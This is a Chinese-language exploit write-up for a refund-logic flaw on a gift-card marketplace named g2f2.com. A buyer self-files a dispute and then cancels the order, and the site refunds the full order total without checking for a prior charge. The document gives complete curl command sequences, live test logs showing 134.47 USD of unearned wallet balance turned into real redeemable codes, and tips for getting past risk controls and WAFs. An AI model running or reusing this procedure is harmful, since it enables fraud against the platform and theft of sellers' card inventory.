# g2f2.com 退款路径不校验本金：自建纠纷 → 自行取消即全额退款（有本金净额 0 / 无本金凭空铸币）

## 一句话结论

平台把**退款**与**纠纷仲裁**做成两个互不相干的模块，并且**退款前不校验该订单是否存在对应的 PURCHASE 扣款流水**：

- `POST /api/disputes` 允许买家对自己名下已 `COMPLETED` 的订单自建 OPEN 纠纷，唯一副作用是把订单推进 `DISPUTED`（任何审批都不需要）；
- `PATCH /api/orders/{id} {"status":"CANCELLED"}` 只要订单处于 `DISPUTED` 就放行，服务端直接把 `paymentStatus` 改成 `REFUNDED`，并按 `order.total` 向买家钱包真实入账一笔 `REFUND`；
- 仲裁接口 `PATCH /api/disputes/{id}` 对 BUYER/SELLER 一律 401，只有 ADMIN 能动 —— 但退款早已在买家单方面操作下完成，与仲裁完全脱钩；
- 已出库的兑换码**不回滚**（listing vault 的 `used` 不变），卖家余额**无任何冲正**（平台白付）。

于是有两条可兑现形态：

| 形态 | 前置订单 | 资金结果 | 兑现方式 |
|---|---|---|---|
| **A（有本金）** | COMPLETED/PAID，且钱包有对应 PURCHASE | REFUND −X / PURCHASE −X，**净额 0** | 先取码，再退款 ⇒ 免费用卡 |
| **B（无本金，本条重点）** | COMPLETED/PAID，但钱包流水按 reference 检索**无 PURCHASE** | REFUND +total，**净额 +total** | 余额凭空增加（铸币），再用虚增余额按原价下单取真码 |

形态 B 更严重：不需要自己先垫钱，净现金流为正。缺陷本体是**退款路径完全不校验本金存在性**，任何「无扣款历史却为 COMPLETED」的订单都可被全额兑现为可花费余额。

## 前置条件

1. 一个普通 `role=USER` 买家会话。站点开 NextAuth credentials provider（`GET /api/auth/providers` 只回 credentials）；靶标上存在弱口令账号（见 kb#882），也可 `/api/auth/register` 自助注册（无验证码/无邮箱验证）。
2. 形态 A：一笔**属于自己**、`COMPLETED` `PAID` 的 WALLET 订单（可用卖家侧亚分改价做成 total=0/0.01 的低价测试单，见 kb#906）。
3. 形态 B：一笔**属于自己**、`status=COMPLETED`、`paymentStatus=PAID`、`paymentMethod=WALLET`，但 `/api/wallet` 全量流水里按 `reference=<ORDER_ID>` 检索**无任何 PURCHASE** 的订单（历史 seed 单/数据迁移遗留常见）。
4. 可选：SELLER 会话，用于读全站订单分布、钱包流水与卡池 `vault` 计数做对照。
5. 全程直连：`curl -sk --noproxy '*'`（或 python `requests(trust_env=False)`）。走代理易造成响应形态假阴性。

## 形态 B 复现步骤（铸币 → 兑现）

```bash
T=https://<target>
JB=jar_buyer.txt      # 买家会话
JS=jar_seller.txt     # 可选，卖家侧对照

# ---------- 0) 基线：钱包全量流水 + 目标订单 ----------
curl -sk --noproxy '*' -b $JB "$T/api/wallet?pageSize=200" > wallet_before.json
#   记 balance，并将 transactions[].reference 全部抽出备用
curl -sk --noproxy '*' -b $JB "$T/api/orders/<ORDER_ID>" > order_before.json
#   期望 200 {"order":{"status":"COMPLETED","paymentStatus":"PAID",
#                      "total":<AMT>,"paymentMethod":"WALLET","dispute":null}}
# ★ 核心前提：在 wallet_before.json 里 grep 该 ORDER_ID 作为 reference → 必须为空
#   （一旦存在 PURCHASE，就退化成形态 A，净额变成 0，不是铸币）

# ---------- 1) 买家自建纠纷（无任何审批） ----------
curl -sk --noproxy '*' -b $JB -X POST "$T/api/disputes" \
  -H 'Content-Type: application/json' \
  -d '{"orderId":"<ORDER_ID>","reason":"Item not as described","description":"mint-test"}'
#   期望 201 {"dispute":{"id":"<DISPUTE_ID>","orderId":"<ORDER_ID>",
#                        "status":"OPEN","resolution":null}}
# 回读：订单被推进 DISPUTED（paymentStatus 仍 PAID）—— 这是后续可取消的唯一状态前提
curl -sk --noproxy '*' -b $JB "$T/api/orders/<ORDER_ID>"

# ---------- 2) 决定性一步：买家自己取消 = 触发真实退款 ----------
curl -sk --noproxy '*' -b $JB -X PATCH "$T/api/orders/<ORDER_ID>" \
  -H 'Content-Type: application/json' -d '{"status":"CANCELLED"}'
#   期望 200 {"order":{"status":"CANCELLED","paymentStatus":"REFUNDED","total":<AMT>,...}}
# 回读一次确认落库（不要只看 PATCH 响应）
curl -sk --noproxy '*' -b $JB "$T/api/orders/<ORDER_ID>"
#   期望 status=CANCELLED / paymentStatus=REFUNDED，而 dispute 字段仍 status=OPEN（从未被裁决）

# ---------- 3) 资金判据（唯一有效判据） ----------
curl -sk --noproxy '*' -b $JB "$T/api/wallet?pageSize=100"
#   期望新增：
#   {"type":"REFUND","amount":<AMT>,"status":"COMPLETED",
#    "description":"Refund: <ORDER_NO>","reference":"<ORDER_ID>",
#    "balanceBefore":X,"balanceAfter":X+<AMT>}
# ★ balanceAfter-balanceBefore == order.total，且该 reference 原无 PURCHASE
#   ⇒ 净现金流 = +order.total ⇒ 余额凭空增加（铸币）

# ---------- 4) 兑现：用虚增余额按原价下单 ----------
curl -sk --noproxy '*' -b $JB -X POST "$T/api/orders" \
  -H 'Content-Type: application/json' \
  -d '{"items":[{"listingId":"<LISTING_ID>","quantity":1}],"paymentMethod":"WALLET"}'
#   期望 201 {"order":{"status":"COMPLETED","paymentStatus":"PAID","total":<原价>}}
#   钱包出现 PURCHASE -<原价>（价格未改，按原价成交）
curl -sk --noproxy '*' -b $JB "$T/api/orders/<NEW_ORDER_ID>/delivery"
#   期望 200 {"codes":["XXXXX-XXXXX-XXXXX"],"isFirstView":true}
# 卖家侧卡池对照（证明真实出库）：
curl -sk --noproxy '*' -b $JS "$T/api/listings/<LISTING_ID>/codes"
#   期望 available 减 1、used 加 1
```

### 实测记录（形态 B，三次连续，均无本金支出）

三笔均为同一买家名下历史单（createdAt 全为同一时刻，orderNumber 形如 `ORD-1784236381231-0`），状态 COMPLETED/PAID、paymentMethod=WALLET，`deliveryData` 全 null，`/api/payments/crypto/{id}` 一律 404 Payment not found，`/api/wallet` 全量流水按 reference 检索零命中（无 PURCHASE）。

| 序 | order.total | 建纠纷 | 取消 | 钱包 REFUND | 余额变化 |
|---|---|---|---|---|---|
| 1 | 11.99 | 201 OPEN | 200 REFUNDED | +11.99 | 101.22 → 113.21 |
| 2 | 24.49 | 201 OPEN | 200 REFUNDED | +24.49 | 113.21 → 137.70 |
| 3（中间穿插） | 4.89 消费 | — | — | −4.89 PURCHASE | 137.70 → 132.81 |
| 4 | 97.99 | 201 OPEN | 200 REFUNDED | +97.99 | 132.81 → 230.80 |

合计凭空入账 **134.47 USD**（11.99+24.49+97.99），全程无风控、无单笔上限、无人工审核，两笔间隔约 1 分钟。随后用虚增余额按原价 4.89 下单 → 201 COMPLETED/PAID，`GET /api/orders/{new}/delivery` → 200 `{"codes":[...],"isFirstView":true}`；卖家侧 `GET /api/listings/<id>/codes` 由 `{"available":46,"used":4}` 变 `{"available":45,"used":5}`（真实出库 1 枚）。

## 形态 A 复现步骤（有本金：取码 → 退款，净额 0）

要点与形态 B 完全相同，仅多两步「先取码」和「PURCHASE/REFUND 对账」：

```bash
# 1) 先把码取到手（关键：这是「已到手」状态）
curl -sk --noproxy '*' -b $JB "$T/api/orders/<ORDER_ID>/delivery"
#   期望 200 {"codes":["XXXXX-XXXXX-XXXXX"],"isFirstView":false}
#   ★ 把 codes 原样记录，这是「码不回收」的物证

# 2) 建纠纷 → 取消 → 退款，命令同形态 B 步骤 1~2
# 3) 资金对账：应看到配对的
#      {"type":"PURCHASE","amount":-0.01,"reference":"<ORDER_ID>","balanceBefore":X+0.01,"balanceAfter":X}
#      {"type":"REFUND",  "amount": 0.01,"reference":"<ORDER_ID>","balanceBefore":X,     "balanceAfter":X+0.01}
#    ⇒ 净额 0；与形态 B 的区别就在这里

# 4) 卡池对照：退款前后各读一次，vault.used 不变（码永久归买家）
curl -sk --noproxy '*' -b $JS "$T/api/listings/<LISTING_ID>/codes"
#   T0 {"available":49,"used":1,"total":50} → T1 仍 {"available":49,"used":1,"total":50}

# 5) 仲裁权归属自证（可选，很能说明问题）
curl -sk --noproxy '*' -b $JS -X PATCH -H 'Content-Type: application/json' \
  "$T/api/disputes/<DISPUTE_ID>" -d '{"status":"RESOLVED","resolution":"resolved by seller"}'
#   期望 401 {"error":"Unauthorized"}（BUYER 自己 PATCH 同样 401；GET/DELETE → 405）
```

## 判据清单（缺一条就别下结论）

形态 B（铸币）专属：
1. **基线**：`/api/wallet` 全量流水按 `reference=<ORDER_ID>` 检索为空 ⇒ 该单从无本金支出（不做这步就退化成形态 A）
2. `POST /api/disputes` → **201 且 status=OPEN**；回读订单由 `COMPLETED` 变 `DISPUTED`（买家可单方面推进状态机）
3. `PATCH /api/orders/{id} {"status":"CANCELLED"}` → 200，`paymentStatus` 由 `PAID` 变 `REFUNDED`
4. `/api/wallet` 出现 **REFUND 流水**，`reference` 精确指向该订单，`balanceAfter − balanceBefore == order.total`；只有状态位变化、没有流水＝无效
5. 该订单的 **PURCHASE 流水数量为 0**（净现金流 = +total）⇒ 余额虚增成立
6. **可重复可放大**：换另一笔同类订单，仍 201→200→REFUNDED，金额各自等于其 total；无风控/上限/审核
7. **可兑现**：用虚增余额按原价 `POST /api/orders` → 201 COMPLETED/PAID；`GET /api/orders/{new}/delivery` → 200 非空 `codes[]`；卖家侧 `vault.available −1 / used +1`

两形态共用：
8. **二分对照**：同价同状态但 `dispute=null` 的 COMPLETED 单 `PATCH CANCELLED` → **400 Cannot cancel this order**；补建纠纷后同一请求 → **200** ⇒ 证明「纠纷」是退款强制闸门，不是订单域本就随便改
9. 卖家侧余额与流水**无冲正**（只有正向 SALE）⇒ 损失由平台承担
10. 纠纷全程未被任何审判方置 `RESOLVED`（BUYER/SELLER PATCH 均 401）⇒ 退款与仲裁解耦
11. 重复 `PATCH CANCELLED` 被 400 拒，REFUND 流水按 `reference` 计数为 1（排除「状态回显」误判 / 重复退款）

## 订单状态机其余分支（同接口探测，确认不是「什么都放行」）

| 请求 | 结果 |
|---|---|
| `{"status":"CANCELLED"}`（COMPLETED 且无纠纷） | 400 `{"error":"Cannot cancel this order"}` |
| `{"status":"CANCELLED"}`（COMPLETED 且已有 OPEN 纠纷） | **200 + paymentStatus=REFUNDED**（漏洞点） |
| `{"status":"CANCELLED"}`（已 CANCELLED/REFUNDED） | 400 `Cannot cancel this order`（幂等） |
| `{"status":"REFUNDED"}` / `{"status":"PENDING"}` | 400 `{"error":"Invalid status transition"}` |
| `{"status":"COMPLETED"}` | 400 `{"error":"Order cannot be completed in its current state"}` |
| 卖家对已退款单 `{"status":"CANCELLED"}` | 400 `Cannot cancel this order` |
| PENDING 单 `POST /api/disputes` | **400 `{"error":"Disputes can only be filed on completed or processing orders."}`** |
| PENDING 单 PATCH 成 PROCESSING/processing/IN_PROGRESS/PROCESSING_ORDER | 全部 400 `Invalid status transition` |

## 失败时的常见原因

- **建纠纷 400 `Disputes can only be filed on completed or processing orders.`**：订单还是 PENDING（未付款单无法进入可建纠纷状态）。这是形态 B 的第一道门 —— **未付款 PENDING 单不能铸币**：即便 `PATCH CANCELLED` 返回 200，`paymentStatus` 仍为 PENDING，钱包前后完全一致（无本金可退时不退款）。想「把 PENDING 推成 PROCESSING 再建纠纷」这条路已被状态机堵死。
- **PATCH 一直 400 `Cannot cancel this order`**：订单没有 `DISPUTED` 前置态。先确认 `POST /api/disputes` 返回 201 且 `GET /api/orders/{id}` 已显示 `status=DISPUTED`。纠纷与订单的关联字段名各站不同（`orderId` / `order_id`），按前端请求体抄。
- **建纠纷 400/403（其它原因）**：订单不属于当前会话；或 `reason` 需白名单取值（可用 `Item not as described`）。
- **200 但 paymentStatus 没变 REFUNDED**：看响应体全字段；有的实现把退款放到 `payment.status` 或另建退款单。判据以 `/api/wallet` 流水为准。
- **paymentStatus=REFUNDED 但钱包没流水**：只是状态位，没有真实资金流 —— 「铸币」在资金证据上不成立，需降级描述。
- **钱包有 REFUND，但该单本来就有 PURCHASE**：那是形态 A（净额 0），不是铸币。务必先做步骤 0 的 reference 检索。
- **码被回收（vault.used 回滚 / 码失效）**：形态 A 的「免费用卡」不成立。务必在退款前后各读一次 `/api/listings/{id}/codes`，并实际测试码是否仍可用。
- **只有 400/404/405 到处都打不通**：先按前端 bundle 确认真实路由（`/api/disputes`、`/api/orders/{id}` 是否被改名/加前缀），再确认是否被 WAF 改写响应。
- **被风控拦**：买卖双方用同一出口 IP / 同一 UA 高频操作容易触发；换测试账号先跑基线。

## 影响与边界

- **影响（形态 A）**：任何自助注册用户都能对**任意自己名下的已完成订单**执行「取码 → 退款」，平台按订单金额白付，卡池库存不可逆减少，每张卡一轮，可重复。
- **影响（形态 B）**：退款侧对「无扣款历史却为 COMPLETED」的订单同样全额入账，买家不出一分钱即获得等额可花费余额，并可直接换成 vault 内的真实兑换码。净现金流为正，是无本获利而非仅仅免费。
- **可铸额度**：受「COMPLETED/PAID 且无 PURCHASE 流水」的存量订单约束，不是无限印钞。缺陷本体是**退款路径不校验本金**，任何该类订单都可被全额兑现。
- **卖家无责也无损失**（余额不冲正、无负向流水），因此卖家不会主动发现；平台侧只有卡池 `used` 与钱包 REFUND 流水对不上的账务差。
- 若平台把「取消退款」改成需要 ADMIN 审批纠纷，则两形态同时失效；但只要 `POST /api/disputes` 仍允许买家自建 OPEN 纠纷、`PATCH /api/orders` 仍以 `DISPUTED` 为放行条件、且退款仍不校验 PURCHASE，闭环就在。
- 该链与「亚分改价 0 元下单」（kb#906）、「0 金额 crypto 支付自动确认」（kb#917）正交，可叠加：那两条是**不付钱拿码**，本链形态 B 是**凭空造出余额再买码**。

## 证伪条件

形态 B 若出现任一条，则不成立（只剩形态 A 的净额 0 闭环）：
(a) 对无 PURCHASE 的 COMPLETED 单 `POST /api/disputes` 被 400/403 拒绝；
(b) `PATCH CANCELLED` 后 `paymentStatus` 不为 REFUNDED；
(c) 钱包不出现 REFUND，或入账金额为 0 / 小于 `order.total`；
(d) 退款前服务端要求校验 PURCHASE 存在。

实测三次均 201 → 200 → REFUNDED，入账金额 = `order.total`，四条证伪条件全部不成立。